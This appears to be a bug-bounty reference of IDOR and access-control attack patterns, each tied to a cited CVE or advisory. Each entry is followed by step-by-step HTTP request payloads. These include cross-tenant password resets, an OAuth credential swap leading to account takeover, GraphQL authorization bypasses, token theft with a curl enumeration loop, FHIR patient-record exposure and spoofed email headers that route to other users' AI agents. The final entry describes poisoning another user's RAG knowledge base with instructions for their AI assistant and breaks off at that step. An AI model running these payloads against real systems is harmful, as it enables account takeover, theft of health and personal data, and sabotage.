# Pattern: URL path ID is validated, body ID is not re-validated against session scope

# Example 1 — Cross-workspace password reset (Briefer pattern):
POST /workspaces/YOUR_WORKSPACE_UUID/users/VICTIM_USER_UUID/reset-password HTTP/1.1
Host: target.com
Cookie: <your-admin-session>
# URL workspace UUID matches your session → auth passes
# Victim user UUID is in a different workspace → ownership not checked
→ Response includes plaintext new password for victim

# Example 2 — Cross-workspace schedule injection (body param not validated):
POST /workspaces/YOUR_WORKSPACE_UUID/documents/YOUR_DOC_UUID/schedules HTTP/1.1
Cookie: <your-admin-session>
Content-Type: application/json
{
  "scheduleParams": {
    "documentId": "VICTIM_DOC_UUID"   ← body param overrides path param, not validated
  }
}
→ Scheduled execution runs against victim's document

# General testing procedure:
# 1. Find any URL-path-scoped endpoint: /api/orgs/{orgId}/resources/{resourceId}/action
# 2. Use your own org's valid {orgId} in the URL
# 3. Substitute a foreign {resourceId} or add a foreign ID in the request body
# 4. Observe whether the action affects the foreign resource despite your session scope

# Common body parameter names that override path params:
# documentId, targetUserId, sourceId, resourceId, projectId, workspaceId, tenantId
# Often found in: schedule/automation creation, copy/clone operations, batch actions

# Burp tip: in Proxy history, compare the IDs in the URL vs. the body — any discrepancy
# is a split-trust candidate. Swap the body ID to a foreign value and replay.
```
**Source:** https://github.com/briefercloud/briefer/issues/369

---

## Multi-Auth-Collection Auto-Increment ID Collision IDOR
**Reference type:** Sequential integer (colliding across auth collections)
**API pattern:** REST (CMS / multi-collection platform APIs)
**Authorization flaw:** A platform with multiple user authentication collections (e.g., `admins` and `customers`) generates auto-increment primary keys independently per collection when using relational databases (PostgreSQL serial, MySQL auto_increment, SQLite ROWID). When the access control layer checks numeric ID equality but not collection context, User ID 5 in `admins` and User ID 5 in `customers` are treated as the same object. An admin (id=5) can read, write, or delete the preferences/data of a customer (id=5) and vice versa.
**Escalation:** Horizontal (cross-collection data access)
**Business impact:** Authenticated users in any auth collection can access or sabotage data belonging to users in other collections who happen to share the same numeric ID. High probability of collision in any platform with multiple user types. Confirmed in Payload CMS v3 < 3.74.0 (CVE-2026-25574) affecting PostgreSQL and SQLite adapters.
**Test payload:**
```http
# Step 1: Identify your own ID in your collection:
GET /api/users/me HTTP/1.1
Cookie: <admin-session>
→ {"id": 5, "email": "admin@example.com", "collection": "admins"}

# Step 2: Target the preferences/data endpoint for id=5 (your ID):
GET /api/payload-preferences/5 HTTP/1.1
Cookie: <admin-session>
→ Returns your preferences

# Step 3: The same request, but from a different collection perspective
# If a customer also has id=5, your token retrieves their preferences:
# (Test by checking the email/name in the response vs. your own)
DELETE /api/payload-preferences/5 HTTP/1.1
Cookie: <admin-session>
→ Deletes preferences of whoever has id=5 (could be another collection's user)

# Step 4: Confirm collision by checking what user_id=5 corresponds to in each collection:
GET /api/admins/5 HTTP/1.1
GET /api/customers/5 HTTP/1.1
# If both return different users → collision confirmed

# Generalization — any platform with multiple user models and integer PKs:
# 1. Get your own integer ID from any auth collection
# 2. Try to access resources scoped to that integer ID across other collections
# 3. Most impactful: preferences, settings, sessions, tokens, MFA devices

# Affected pattern: any framework where collection context is lost after ID extraction
# Particularly: ORMs that look up by PK without scoping to a table/model
# Detection: look for "collection" or "model" fields missing from ACL lookups in source
```
**Source:** https://github.com/payloadcms/payload/security/advisories/GHSA-jq29-r496-r955 (CVE-2026-25574)

---

## SSO Configuration IDOR → OAuth Credential Replacement → ATO Chain
**Reference type:** UUID (`organizationId`)
**API pattern:** REST (SSO/OAuth configuration endpoint)
**Authorization flaw:** The SSO configuration endpoint (`PUT /api/loginmethod`) validates that the caller has a valid session token but does not validate that the `organizationId` in the request body matches the authenticated user's own organization. Any authenticated user (including free-tier) can supply a victim organization's UUID and replace their OAuth client credentials with attacker-controlled ones. The next legitimate user from the victim org who clicks "Login with Google/GitHub" is redirected through the attacker's OAuth app, handing over the authorization code.
**Escalation:** Horizontal → Full Account Takeover chain
**Business impact:** Complete account takeover of all users in any target organization via OAuth hijack. Additionally enables free-tier users to activate paid enterprise SSO/SAML features for free. CVSS 8.8. Confirmed in Flowise (CVE-2026-30823). The pattern recurs in any multi-tenant SaaS that stores OAuth client credentials per organization without validating ownership on update.
**Test payload:**
```http
# Step 1: Normal SSO config — update YOUR organization's OAuth settings:
PUT /api/v1/loginmethod HTTP/1.1
Host: flowise.target.com
Authorization: Bearer <your-jwt>
Content-Type: application/json
{
  "organizationId": "YOUR_ORG_UUID",
  "providers": [{"providerLabel": "Google", "providerName": "google",
    "config": {"clientID": "your-client-id", "clientSecret": "your-secret"},
    "status": "enable"}]
}

# Step 2: IDOR — substitute victim org's UUID in the body (auth still passes):
PUT /api/v1/loginmethod HTTP/1.1
Authorization: Bearer <your-jwt>
Content-Type: application/json
{
  "organizationId": "VICTIM_ORG_UUID",   ← replaced with target organization
  "providers": [{"providerLabel": "Google", "providerName": "google",
    "config": {
      "clientID": "ATTACKER_MALICIOUS_CLIENT_ID",
      "clientSecret": "ATTACKER_MALICIOUS_SECRET"
    },
    "status": "enable"}]
}
→ Victim org's SSO config replaced with attacker's OAuth credentials

# Step 3: Wait for victim org user to click "Login with Google"
# → Victim's browser redirected to Google OAuth with attacker's client_id
# → Authorization code sent to attacker's redirect_uri
# → Attacker exchanges code for access token → full account takeover

# Generalization — test any SSO/IdP configuration endpoint:
# PUT /api/saml/config, PUT /api/sso/settings, PUT /api/identity-providers/{id}
# Key indicator: organizationId, tenantId, or workspaceId in the request BODY (not URL)
#   while authorization only validates the JWT, not that body.orgId === JWT.orgId

# Also test: enabling/disabling SSO for another org (could lock users out)
PUT /api/v1/loginmethod {"organizationId": "VICTIM_ORG", "providers": [], "status": "disable"}
# → Disables SSO for victim org → their users can no longer log in (DoS)
```
**Source:** https://github.com/FlowiseAI/Flowise/security/advisories/GHSA-cwc3-p92j-g7qm (CVE-2026-30823)

---

## GraphQL Federation Interface Directive Bypass
**Reference type:** Object ID (via inline/named fragment on implementing type)
**API pattern:** GraphQL (Apollo Federation with `@authenticated` / `@requiresScopes` / `@policy`)
**Authorization flaw:** Apollo Federation access-control directives placed on a GraphQL **interface** type or field are not inherited by implementing concrete types. When a client queries the same field via an inline or named fragment on the implementing type rather than the interface, the directive check is not applied to the concrete type resolver. This is a spec-compliant behavior that creates a systematic authorization gap.
**Escalation:** Horizontal / Vertical (any field protected only at interface level)
**Business impact:** Every field guarded exclusively with `@authenticated` or `@requiresScopes` on an interface is silently unprotected when accessed via the implementing type. Unauthenticated callers can access fields the developer believed were locked. Affects `@apollo/composition` < 2.9.5 / 2.10.4 / 2.11.5 / 2.12.1.
**Test payload:**
```graphql
# Step 1: Identify interfaces with access-control directives via introspection:
query {
  __schema {
    types {
      name
      kind
      interfaces { name }
      fields {
        name
        isDeprecated
      }
    }
  }
}
# Look for: interface types with fields, and concrete types that implement them

# Step 2: Normal query via interface — directive fires, access denied:
query AuthRequired {
  node(id: "user_abc123") {
    ... on Node {        # Node is the interface — @authenticated applied here
      id
      sensitiveField    # access denied to unauthenticated callers
    }
  }
}
→ 401 Unauthorized (directive correctly enforced on interface)

# Step 3: Bypass — query via concrete implementing type instead:
query BypassAuth {
  node(id: "user_abc123") {
    ... on User {        # User implements Node — directive NOT re-applied
      id
      sensitiveField     # returns data despite @authenticated on interface
      email
      role
      creditCardNumber
    }
  }
}
→ 200 OK with sensitive data (directive only fires on interface, not concrete type)

# Step 4: Named fragment variant (same bypass):
fragment UserFields on User {
  id
  sensitiveField
}

query BypassAuthNamed {
  node(id: "user_abc123") {
    ...UserFields   ← spreads onto User, not Node → directive bypassed
  }
}

# Identification: look for directives in schema that appear only on interface fields
# rover graph introspect → check __Schema for directive locations
# Affected: Apollo Router < 1.63.0 (patch released Nov 2025)
```
**Source:** https://github.com/apollographql/federation/security/advisories/GHSA-mx7m-j9xf-62hw (CVE-2025-64530)

---

## GraphQL Federation @requires Transitive Field Bypass
**Reference type:** GraphQL field dependency (via `@requires` or `@fromContext` resolver chain)
**API pattern:** GraphQL (Apollo Federation)
**Authorization flaw:** When a non-protected field uses `@requires(fields: "protectedField")` to declare a dependency, Apollo Router fetches `protectedField` from the subgraph at resolve time as a dependency computation — **without evaluating `protectedField`'s own `@authenticated` or `@requiresScopes` directive**. Access control is only checked when a field appears explicitly in the client query; transitive dependency fetches are unchecked, exposing the protected data indirectly via any field that depends on it.
**Escalation:** Horizontal (any protected field accessible transitively)
**Business impact:** Protected fields become fully accessible by querying any unprotected field that depends on them. One dependency relationship quietly negates all field-level security. Fixed in `@apollo/composition` ≥ 2.9.5 / 2.10.4 / 2.11.5 / 2.12.1 (Nov 2025).
**Test payload:**
```graphql
# Assume the schema has:
# sensitiveEmail: String @authenticated
# displayLabel: String @requires(fields: "sensitiveEmail")

# Step 1: Direct query — blocked by @authenticated:
query DirectAttempt {
  user(id: "victim-id") {
    sensitiveEmail   # → 401 Unauthorized
  }
}

# Step 2: Transitive bypass — query displayLabel (not protected),
#          which silently fetches sensitiveEmail as a @requires dependency:
query TransitiveBypass {
  user(id: "victim-id") {
    displayLabel     # fetches sensitiveEmail internally, no auth check on dependency
    # displayLabel value may embed or leak the resolved sensitiveEmail
  }
}
→ 200 OK — sensitiveEmail resolved and potentially reflected in displayLabel

# Step 3: Expand to all @requires / @fromContext fields for deeper leak:
query {
  product(id: "prod_123") {
    discountedPrice   # @requires(fields: "internalCostPrice memberTier")
    # fetches internalCostPrice (@authenticated) as dependency without auth check
  }
}

# Discovery procedure:
# 1. rover subgraph introspect https://target.com/subgraph → download SDL
# 2. grep for @requires( in the SDL
# 3. For each @requires, check if the required field has @authenticated/@requiresScopes
# 4. Query the field with @requires using an unauthenticated or low-privilege token
# 5. Observe whether the protected data appears in the response (directly or indirectly)

# Affected: Apollo Router < 1.63.0, @apollo/composition < 2.9.5/2.10.4/2.11.5/2.12.1
```
**Source:** https://github.com/apollographql/federation/security/advisories/GHSA-m8jr-fxqx-8xx6

---

## API Token IDOR with Credential Exposure in DELETE Response
**Reference type:** Integer pair (`userId` + `tokenId`)
**API pattern:** REST
**Authorization flaw:** Token management endpoints (`DELETE /api/users/{userId}/api-tokens/{tokenId}`) validate that the caller is authenticated but not that the authenticated user owns `{userId}`. The DELETE response body compounds this by returning the **plaintext value of the deleted token** — transforming a blind IDOR (silent sabotage) into a credential theft chain. Any authenticated user can delete any other user's API token and receive the raw credential in the response.
**Escalation:** Horizontal
**Business impact:** Dual impact: (1) integration disruption — silently revokes another user's API token, breaking their automations; (2) credential theft — attacker receives the plaintext API token in the response and can impersonate the victim on all platforms that accept that token. Confirmed in Typebot (CVE-2025-64706). The pattern applies to any token revocation endpoint that echoes the token value back.
**Test payload:**
```http
# Step 1: Observe the token delete endpoint format from your own token management:
DELETE /api/users/YOUR_USER_ID/api-tokens/YOUR_TOKEN_ID HTTP/1.1
Host: target.com
Cookie: <your-session>
→ 200 OK {"deleted": true, "token": "tbp_youractualplaintexttoken12345"}

# Step 2: IDOR — substitute victim's userId and tokenId:
DELETE /api/users/VICTIM_USER_ID/api-tokens/VICTIM_TOKEN_ID HTTP/1.1
Host: target.com
Cookie: <your-session>
→ 200 OK {"deleted": true, "token": "tbp_victimplaintexttoken98765"}
# Victim's token is now both revoked AND in attacker's hands

# Step 3: Use the extracted token to impersonate the victim:
GET /api/me HTTP/1.1
Authorization: Bearer tbp_victimplaintexttoken98765
→ Returns victim's full account details as authenticated user

# Token ID enumeration — find victim's token IDs:
GET /api/users/VICTIM_USER_ID/api-tokens HTTP/1.1
Cookie: <your-session>
→ If list endpoint also has IDOR: returns victim's token list with IDs

# Alternative: if userId is sequential, enumerate to find accounts with API tokens:
for uid in $(seq 1 200); do
  curl -s -X DELETE "https://target.com/api/users/$uid/api-tokens/1" \
    -H "Cookie: session=<yours>" | grep -i "token"
done

# General pattern — test any token/credential management endpoint for this dual flaw:
DELETE /api/apikeys/{id}          ← does response echo the key value?
DELETE /api/tokens/{id}/revoke    ← does response include the token?
DELETE /api/credentials/{id}      ← does response include the credential?
POST   /api/tokens/{id}/reset     ← does response echo old + new token?
```
**Source:** https://github.com/baptisteArno/typebot.io/security/advisories/GHSA-grx8-g27p-8hpp (CVE-2025-64706)

---

## IDOR via X-HTTP-Method-Override
**Reference type:** Any (numeric / GUID / hash)
**API pattern:** REST
**Authorization flaw:** Many REST frameworks support HTTP method override via `X-HTTP-Method-Override`, `X-Method-Override`, `X-HTTP-Method` headers, or `_method` POST body parameter. The framework executes the override method. ACL middleware that evaluates access based on the actual HTTP method (e.g., allowing GET but blocking DELETE) doesn't apply the DELETE check when the request arrives as GET + override header — the outer method passes the ACL check while the inner override executes the privileged operation on the target object.
**Escalation:** Horizontal / Vertical
**Business impact:** Delete, modify, or replace another user's resources using a GET or POST that bypasses method-specific ACL rules. Particularly effective when firewalls or WAFs block DELETE/PUT/PATCH but allow GET.
**Test payload:**
```http
# Baseline: DELETE blocked by ACL for non-owner
DELETE /api/users/1002/posts/5001 HTTP/1.1
Authorization: Bearer <your-token>
→ 403 Forbidden

# Method override via header — ACL sees GET, framework executes DELETE:
GET /api/users/1002/posts/5001 HTTP/1.1
Authorization: Bearer <your-token>
X-HTTP-Method-Override: DELETE
→ 200 OK (post deleted — ACL checked GET permission, DELETE executed)

# Try all override header variants:
X-HTTP-Method-Override: DELETE
X-Method-Override: DELETE
X-HTTP-Method: DELETE

# POST body parameter override (Rails/Laravel pattern):
POST /api/users/1002/posts/5001 HTTP/1.1
Content-Type: application/x-www-form-urlencoded
_method=DELETE

# Modify another user's data via hidden PUT:
POST /api/users/1002/profile HTTP/1.1
Content-Type: application/json
X-HTTP-Method-Override: PUT
Authorization: Bearer <your-token>
{"email": "attacker@evil.com"}

# Frameworks that support method override:
# Rails (ActionDispatch)          → _method form body
# Express (method-override npm)   → X-HTTP-Method-Override header
# Laravel                         → X-HTTP-Method-Override or _method
# Spring Boot (HiddenHttpMethodFilter) → _method
# Django REST Framework           → HTTP_X_HTTP_METHOD_OVERRIDE

# Detection:
# 1. OPTIONS /api/resource → check Allow header for DELETE/PUT/PATCH
# 2. Try the restricted method directly → note 403
# 3. Retry as GET + X-HTTP-Method-Override: <blocked_method>
```
**Source:** https://portswigger.net/web-security/access-control

---


---

## IDOR via Search / Filter Parameter Injection
**Reference type:** Numeric / String (query filter value)
**API pattern:** REST / GraphQL
**Authorization flaw:** Search and filter APIs expose parameters such as `filter[owner_id]`, `search[user_id]`, `q=author:X`, `assigned_to=Y`, or `created_by=Z` that control which user's data is returned. The backend queries the database using these values directly without enforcing that the filter scope matches the authenticated session. An authenticated attacker substitutes another user's ID in a filter parameter and receives a full unauthorized data dump in a single API response.
**Escalation:** Horizontal / Tenant isolation
**Business impact:** Mass exfiltration of any user's complete object collection (tasks, tickets, orders, documents) via a single filtered request. Unlike single-object IDOR, filter injection returns all matching objects in one response. Particularly severe in multi-tenant SaaS where `org_id` or `tenant_id` substitution returns competitor data.
**Test payload:**
```http
# Normal search (your own data):
GET /api/tickets?filter[user_id]=1001&status=open HTTP/1.1
Authorization: Bearer <your-token>
→ Returns your 12 open tickets

# Filter injection — substitute victim's user_id:
GET /api/tickets?filter[user_id]=1002&status=open HTTP/1.1
Authorization: Bearer <your-token>
→ If returns user 1002's tickets → mass IDOR confirmed

# Common filter parameter patterns to test:
GET /api/orders?created_by=1002
GET /api/documents?owner=user_1002
GET /api/tasks?assigned_to=1002&project_id=PRJ-001
GET /api/messages?sender_id=1002
GET /api/reports?org_id=competitor-org-id       ← tenant IDOR
GET /api/audit_logs?actor_id=1002               ← another user's action history

# JSON:API filter syntax (Rails/Ember apps):
GET /api/posts?filter[author.id]=1002
GET /api/files?filter[uploaded_by]=user:1002

# GraphQL where-clause filter IDOR:
query {
  tickets(where: { userId: { eq: "1002" } }) {
    id title priority assignee { email }
  }
}

# Elasticsearch filter injection via search API:
POST /api/search HTTP/1.1
Content-Type: application/json
{"query": {"term": {"user_id": "1002"}}, "size": 1000}
→ Returns all of user 1002's indexed documents

# Range sweep for mass enumeration:
GET /api/orders?filter[user_id][gte]=1&filter[user_id][lte]=9999

# High-priority filter params to test:
# user_id, owner, creator, author, assigned_to, submitted_by,
# created_by, updated_by, tenant_id, org_id, company_id, account_id
```
**Source:** https://owasp.org/www-project-top-ten/2021/A01_2021-Broken_Access_Control; https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Insecure%20Direct%20Object%20References


---

## IDOR in Audit Log / Activity Event Endpoints
**Reference type:** Numeric / GUID (`actorId`, `documentId`, `eventId`)
**API pattern:** REST
**Authorization flaw:** Audit log and activity event APIs implement team-level or collection-level authorization — verifying the caller belongs to the right team — but skip individual event ownership validation. A low-privilege user (read-only viewer) can supply another user's `actorId` or `documentId` to retrieve their private event history. The server confirms team membership, not "does this actor ID belong to your session?"
**Escalation:** Horizontal
**Business impact:** Exposure of another user's full audit trail: document titles, access timestamps, action records, and sensitive change history not intended for the querying user. Enables reconnaissance of privileged users' activities or exfiltration of confidential document names via their change events.
**Test payload:**
```http
# Step 1: Retrieve your own events to confirm the API works:
POST /api/events.list HTTP/1.1
Authorization: Bearer <your-token>
Content-Type: application/json
{"actorId": "YOUR_USER_ID"}
→ Returns your own audit events

# Step 2: Enumerate another user's actorId (often leaked via /api/users.list):
POST /api/users.list HTTP/1.1
Authorization: Bearer <your-token>
→ {"users": [{"id": "USER_ID_9982", "name": "Alice Admin", "role": "admin"}, ...]}

# Step 3: Fetch victim's audit events (team-level auth passes, event-level auth missing):
POST /api/events.list HTTP/1.1
Authorization: Bearer <your-token>
Content-Type: application/json
{"actorId": "USER_ID_9982"}
→ Returns admin's full activity history: document names, changes, access times

# Step 4: Substitute documentId to get all events on a specific document:
POST /api/events.list HTTP/1.1
Authorization: Bearer <your-token>
{"documentId": "DOC_UUID_9982"}   ← another user's private document
→ Returns full change log including confidential document title and editor history

# Common audit log endpoint patterns:
GET /api/audit_logs?actor_id=9982
GET /api/activity?user_id=9982
POST /api/events.list {"actorId": "...", "documentId": "..."}
GET /api/users/9982/activity
GET /api/timeline?userId=9982
GET /api/logs?filter[actor]=9982

# Burp tip: look for eventType, eventId, actorId, subjectId, resourceId in log requests
# Always test: can you access events for users you cannot directly view?
```
**Source:** https://github.com/outline/outline/security/advisories/GHSA-h9mv-vg9r-8c7c

---

## IDOR in File Preview / Thumbnail Endpoint
**Reference type:** Numeric (`fileId`, `mediaId`, `attachmentId`)
**API pattern:** REST (media rendering / preview generation)
**Authorization flaw:** File preview and thumbnail generation endpoints receive a `fileId` query parameter and serve a rendered representation (image, PDF preview, text snippet). Access control is enforced on the file download endpoint but not on the preview/thumbnail service, which is treated as a low-sensitivity helper endpoint. Any authenticated user can probe any `fileId` and receive a preview of files they do not own and were never shared with.
**Escalation:** Horizontal
**Business impact:** Unauthorized access to private, unshared files — documents, images, PDFs, spreadsheets — belonging to any other user by enumerating sequential or known file IDs. Particularly severe in cloud storage, document management, and note-taking apps where file contents can be fully reconstructed from previews.
**Test payload:**
```http
# Step 1: Confirm your own file ID from normal app usage:
GET /core/preview?fileId=402&x=250&y=250 HTTP/1.1
Cookie: <your-session>
→ 200 OK — renders preview of your own file

# Step 2: Enumerate adjacent fileIds (often sequential):
GET /core/preview?fileId=401&x=250&y=250 HTTP/1.1
Cookie: <your-session>
→ If 200 OK with another user's file → IDOR confirmed (CVE-2025-64011 Nextcloud pattern)

GET /core/preview?fileId=400&x=250&y=250&mimeFallback=true HTTP/1.1

# Also test with different resolution parameters:
GET /thumbnail?file_id=401&size=large
GET /api/media/401/preview
GET /api/attachments/401/render?page=1
GET /files/preview/401

# Step 3: Mass enumerate using Burp Intruder:
# Payload: fileId=§401§, range from your_id-500 to your_id+500
# Filter: responses with Content-Type image/* or application/pdf → confirmed exposure

# Variant — media proxy IDOR: internal CDN URL constructed from predictable fileId
GET /cdn/files/401/thumbnail.jpg HTTP/1.1
→ Serves unshared file bypassing S3 bucket policy (CDN node pre-fetches without re-auth)

# Detection signals:
# - Sequential integer fileIds or mediaIds in Burp history
# - /preview, /thumbnail, /render, /view endpoints in JS source
# - Content-Type image/* in responses from non-download paths
```
**Source:** https://gist.github.com/tarekramm/586dfe2d113fedfee6d71182570fc090 (CVE-2025-64011)

---

## IDOR in FHIR / Healthcare API Patient Compartment
**Reference type:** UUID / resource ID (FHIR resource type)
**API pattern:** REST (HL7 FHIR API, SMART on FHIR OAuth2-scoped)
**Authorization flaw:** FHIR APIs issue patient-scoped OAuth2 tokens that are intended to grant access only to the authenticated patient's own records. Some FHIR resource types (CareTeam, Observation, DocumentReference) fail to implement the patient compartment filtering interface. When the resource service omits the patient UUID binding parameter, the scope enforcement logic never fires — any patient token accesses all patients' records of that resource type.
**Escalation:** Horizontal (patient-scoped token → all-patients PHI)
**Business impact:** Protected Health Information (PHI) exposure — care team compositions, provider assignments, patient-provider relationships, and clinical records system-wide — accessible with any patient's legitimate OAuth2 token. HIPAA breach potential across the entire EHR system. Confirmed in OpenEMR CVE-2026-24487 (CareTeam endpoint, CVSS High).
**Test payload:**
```http
# Step 1: Obtain a patient-scoped SMART on FHIR token:
POST /oauth/token HTTP/1.1
{"grant_type": "authorization_code", "code": "<patient-auth-code>",
 "scope": "patient/CareTeam.read patient/Patient.read"}
→ {"access_token": "patient_token_XYZ", "patient": "patient-uuid-1001"}

# Step 2: Query your own CareTeam (expected to work):
GET /fhir/CareTeam?patient=patient-uuid-1001 HTTP/1.1
Authorization: Bearer patient_token_XYZ
→ Returns your own care team data

# Step 3: Remove patient filter or substitute another patient's UUID:
GET /fhir/CareTeam HTTP/1.1
Authorization: Bearer patient_token_XYZ
→ If returns ALL patients' care teams → compartment filter missing → IDOR confirmed

GET /fhir/CareTeam?patient=patient-uuid-1002 HTTP/1.1
Authorization: Bearer patient_token_XYZ
→ Returns another patient's care team and provider assignments

# Step 4: Test other FHIR resource types for same missing compartment filter:
GET /fhir/Observation HTTP/1.1      ← lab results, vitals for all patients?
GET /fhir/DocumentReference HTTP/1.1 ← clinical notes for all patients?
GET /fhir/AllergyIntolerance HTTP/1.1
GET /fhir/MedicationRequest HTTP/1.1
GET /fhir/Appointment HTTP/1.1

# SMART on FHIR scope substitution bypass:
# If the token scope is validated but the resource filter is not enforced per-call:
GET /fhir/Patient HTTP/1.1           ← all patients enumerated with patient-scoped token
GET /fhir/Patient?_count=100 HTTP/1.1

# Testing tools:
# - HAPI FHIR testserver: https://hapi.fhir.org/baseR4
# - inferno-community SMART on FHIR test suite
# - Postman with FHIR + SMART on FHIR OAuth2 flow

# Identification signals:
# - /fhir/ URL prefix, OData-like query params (?_count, ?_format=json)
# - x-api-version: R4 or FHIR version headers
# - Response contains resourceType: "Bundle" with entry array
```
**Source:** https://github.com/openemr/openemr/security/advisories/GHSA-4frq-f657-hwrc (CVE-2026-24487)

---

## IDOR via Inbound Email Header Routing
**Reference type:** Agent name / object instance ID (email headers)
**API pattern:** REST / Email (inbound email-to-agent routing)
**Authorization flaw:** Platforms that process inbound emails and route them to internal objects (agents, tickets, conversation threads, Durable Object instances) parse the `Message-ID` and `References` headers to determine the destination. These headers are fully attacker-controlled in any email the attacker sends. With no cryptographic validation or origin verification of the header values, an attacker can craft email headers to route the inbound message to an arbitrary internal object — including another user's agent or conversation thread — triggering actions, injecting content, or accessing state belonging to other users.
**Escalation:** Horizontal / Vertical
**Business impact:** Unauthorized access to or manipulation of any internal object reachable via email routing: AI agent sessions, support tickets, conversation threads, or Durable Object instances. Enables session hijacking, conversation injection, or triggering privileged actions in another user's context. Confirmed in Cloudflare Agents SDK CVE-2026-1664 (all versions < 0.3.7, CWE-639).
**Test payload:**
```
# Context: a platform routes inbound emails to agents/objects via Message-ID/References headers

# Normal email reply — routing uses References header to find the original conversation:
From: attacker@evil.com
To: platform-inbound@target.com
Subject: Re: My support ticket
References: <ticket-9001.abc123@platform.target.com>   ← legitimate ticket ID
Message-ID: <attacker-reply.xyz@evil.com>
[Body: normal reply]
→ Routed to ticket 9001 — correct behavior

# IDOR attack — craft References header to point to another user's object:
From: attacker@evil.com
To: platform-inbound@target.com
Subject: Re: Something
References: <ticket-9002.def456@platform.target.com>   ← victim's ticket ID
Message-ID: <attacker-payload.abc@evil.com>
[Body: injected content or trigger payload]
→ Message routed to victim's ticket 9002 — no auth check on header value

# Cloudflare Agents SDK specific (CVE-2026-1664):
# createHeaderBasedEmailRouter() derives agentName and agentId from:
#   Message-ID: <agentId.agentName@agents.domain>
#   References: <agentId.agentName@agents.domain>
# Craft to target another user's Durable Object:
References: <VICTIM_AGENT_ID.VICTIM_AGENT_NAME@agents.target.com>
# → Inbound email processed by victim's agent instance

# Discovery steps:
# 1. Intercept legitimate inbound email acknowledgment to extract ID format
# 2. Enumerate agentId/ticketId from app UI, API responses, or error messages
# 3. Send spoofed email with crafted References header to platform's inbound address
# 4. Observe side effects: did the email appear in victim's inbox? Did it trigger an action?

# High-value targets for email routing IDOR:
# - Support ticket systems (Zendesk, Freshdesk, Intercom custom inbound handlers)
# - AI agent platforms with email-to-agent capability
# - CRM conversation threads with inbound email routing
# - Any platform advertising "reply to this email to respond to your ticket"
```
**Source:** https://advisories.gitlab.com/pkg/npm/agents/CVE-2026-1664/; https://www.sentinelone.com/vulnerability-database/cve-2026-1664/

---

## Cross-Workspace Bulk Mutation IDOR
**Reference type:** UUID (object ID in bulk update payload)
**API pattern:** REST (bulk/batch mutation endpoint)
**Authorization flaw:** Bulk update endpoints accept an array of object IDs and a shared mutation (date change, status update, tag assignment). The decorator validates that the caller is a member of the *project specified in the URL*, but the database query fetches all objects matching the supplied IDs without applying workspace or project boundary filters. Any authenticated user can include a foreign object's UUID in the bulk array and the mutation applies to it — silently crossing workspace and organization boundaries.
**Escalation:** Horizontal / Tenant isolation
**Business impact:** Cross-organization data tampering via bulk mutation — modify, corrupt, or disrupt issue timelines, dates, priorities, or statuses in any workspace across the entire instance. Enables sabotage of competitor timelines, schedule manipulation, or silent data corruption without direct read access. Confirmed in Plane CVE-2026-39374 (CVSS 6.5 Medium).
**Test payload:**
```http
# Step 1: Observe your own bulk update request format:
POST /api/workspaces/YOUR_SLUG/projects/YOUR_PROJECT_ID/issue-dates/ HTTP/1.1
Authorization: Bearer <your-token>
Content-Type: application/json
{
  "updates": [
    {"id": "YOUR_ISSUE_UUID", "start_date": "2026-07-01", "target_date": "2026-07-15"}
  ]
}
→ 200 OK — your issue dates updated

# Step 2: Insert a foreign issue UUID into the updates array:
POST /api/workspaces/YOUR_SLUG/projects/YOUR_PROJECT_ID/issue-dates/ HTTP/1.1
Authorization: Bearer <your-token>
Content-Type: application/json
{
  "updates": [
    {"id": "VICTIM_ISSUE_UUID_FROM_ANOTHER_WORKSPACE",
     "start_date": "2020-01-01", "target_date": "2020-01-02"}
  ]
}
→ If 200 OK → victim's issue dates changed → cross-workspace IDOR confirmed

# Step 3: Mix legitimate and foreign IDs in one bulk request:
{
  "updates": [
    {"id": "YOUR_ISSUE_UUID",   "target_date": "2026-07-15"},
    {"id": "VICTIM_ISSUE_UUID", "target_date": "2020-01-01"}   ← foreign org
  ]
}
→ Server processes entire array; your issue updated correctly, victim's date sabotaged

# General pattern — test ANY bulk/batch endpoint:
POST /api/workspaces/<slug>/projects/<id>/bulk-archive   {"issue_ids": ["VICTIM_UUID"]}
POST /api/workspaces/<slug>/projects/<id>/bulk-delete    {"ids": ["VICTIM_UUID"]}
POST /api/workspaces/<slug>/projects/<id>/bulk-assign    {"ids": ["VICTIM_UUID"], "assignee": "attacker"}
PATCH /api/items/bulk  {"items": [{"id": "VICTIM_UUID", "status": "cancelled"}]}

# ID discovery for foreign objects:
# - UUIDs often leaked in public changelogs, RSS feeds, embeds, webhook payloads
# - If API supports /api/issues/search with open access → enumerate foreign UUIDs

# Auth check pattern to audit in source code:
# @allow_permission decorator fires → only checks project membership in URL
# Issue.objects.filter(id__in=issue_ids) → no .filter(project=project) applied
# The missing boundary filter is the vulnerability
```
**Source:** https://github.com/makeplane/plane/security/advisories/GHSA-4q54-h4x9-m329 (CVE-2026-39374)


---

## RAG / Vector Store Knowledge Base Collection IDOR
**Reference type:** UUID (collection name / knowledge base ID / dataset ID)
**API pattern:** REST (AI/LLM platforms with RAG capabilities)
**Authorization flaw:** LLM platforms supporting Retrieval-Augmented Generation expose retrieval and document processing endpoints that accept a `collection_name`, `kb_id`, or `dataset_id` parameter in the request body. The authorization validation function checks only for specific ID prefixes that identify user-owned objects (e.g., `user-memory-`, `file-`). Knowledge base collections use raw UUIDs without these prefixes, causing the validation to reach an else-less default branch that implicitly allows access. Any authenticated user can query, overwrite, or batch-process any other user's knowledge base by supplying its UUID. The write variant creates a RAG poisoning attack: injecting false or malicious content into a victim's knowledge base causes the AI assistant to include attacker-controlled content in all future responses, and this persists across sessions.
**Escalation:** Horizontal (read IDOR) + Horizontal write (RAG poisoning)
**Business impact:** (1) Read: extract private documents, internal policies, confidential business data from victim's RAG knowledge base. (2) Write/Poison: inject false facts, phishing content, or tool-calling instructions into the victim's AI assistant's knowledge base — all future responses on the topic are poisoned. Unlike prompt injection, RAG poisoning persists indefinitely until explicitly removed. (3) Delete: overwrite/clear victim's knowledge base destroying their AI's curated knowledge.
**Test payload:**
```http
# Step 1: Find victim knowledge base UUIDs
# - GET /api/v1/knowledge/ → may return all knowledge bases (check for cross-user leakage)
# - Burp: search history for "collection_name" or "dataset_id" in JSON responses
# - Check public API documentation for the platform

# Step 2: Read IDOR — query victim's knowledge base (Open-WebUI pattern):
POST /api/v1/retrieval/query/doc HTTP/1.1
Host: target.com
Authorization: Bearer <your-token>
Content-Type: application/json
{
  "collection_name": "<victim-kb-uuid>",
  "query": "confidential salary strategy",
  "k": 50
}
→ Returns 50 most relevant chunks from victim's knowledge base

# Step 3: Write IDOR — inject malicious content (RAG poisoning):
